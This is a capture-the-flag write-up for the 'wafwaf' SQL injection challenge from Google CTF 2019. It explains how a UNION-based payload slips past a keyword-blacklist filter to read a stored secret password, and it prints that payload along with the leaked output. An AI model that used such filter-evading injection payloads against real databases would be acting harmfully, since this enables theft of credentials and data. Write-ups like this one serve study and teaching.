# wafwaf — Google CTF 2019 Beginners Quest

**Bug:** SQL injection behind a naive blacklist WAF.

`main.py` builds the query by interpolation:

```python
q = 'select name, population from users where name = "%s";' % name
```

Defenses: `name = name.lower()`, forbidden chars `# < > = % -`, forbidden
words `or is like join 0 limit char`. The goal is to read
`users.secret_password` (the flag).

## Exploit
A UNION-based injection that uses none of the blacklisted tokens (no `=`,
no `-`, no `or`/`char`/`0`, etc.). We re-shape the `users` row into aliases
`a,b,c,d` and select `b` (name) and `d` (secret_password) for `a` (id)
`between 1 and 1`:

```
1" union select b,d from (SELECT 1 as a, 2 as b, 3 as c, 4 as d
where false union select * from users) where a between 1 and 1 /*
```

The outer result `(b,d)` is rendered into the page's two output slots, so the
secret appears in the "population" position:

```
There are currently <em>australia</em> CTF{...} in your area.
```

## Verification
`solve.py <url>` sends the payload and parses the leaked value. Verified
end-to-end locally (Flask app + a seeded `schema.sql`, see
`schema.sql.example`): the benign query returns only the population, and the
payload exfiltrates the seeded flag `CTF{__WPB_RUNTIME_FLAG_PLACEHOLDER__}`.
(The real flag is whatever the server's private `schema.sql` stores.)
